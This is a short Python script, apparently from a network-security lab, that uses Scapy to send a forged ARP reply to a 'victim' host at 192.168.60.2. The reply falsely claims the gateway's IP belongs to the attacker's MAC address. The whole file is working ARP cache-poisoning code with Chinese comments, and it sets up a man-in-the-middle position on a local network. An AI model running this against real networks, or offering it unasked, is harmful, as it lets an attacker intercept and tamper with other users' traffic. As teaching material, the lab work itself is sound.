from scapy.arch import get_if_hwaddr
from scapy.layers.l2 import getmacbyip, Ether, ARP
from scapy.sendrecv import sendp

IP_A = "192.168.60.2"  # 受害者A的IP地址
IP_B = "192.168.60.1"  # 网关B的IP地址

iface = "eth0"

MAC_M = get_if_hwaddr(iface)  # 攻击者M的MAC地址
MAC_A = "16:1d:99:93:2a:7e"  # 受害者A的MAC地址

print(f"MAC_A: {MAC_A}")
print(f"MAC_M: {MAC_M}")

ether = Ether(src=MAC_M, dst=MAC_A)  # 定向发送给受害者A

arp = ARP()  # 构造ARP应答报文
arp.op = 2  # ARP Reply
arp.hwsrc = MAC_M  # 伪造发送方MAC是攻击者M
arp.psrc = IP_B  # 伪造发送方IP是网关B
arp.hwdst = MAC_A  # 目标MAC地址是受害者A
arp.pdst = IP_A  # 目标是A

pkt = ether / arp

print("[*] Sending spoofed ARP reply...")
sendp(pkt, iface=iface, verbose=False)
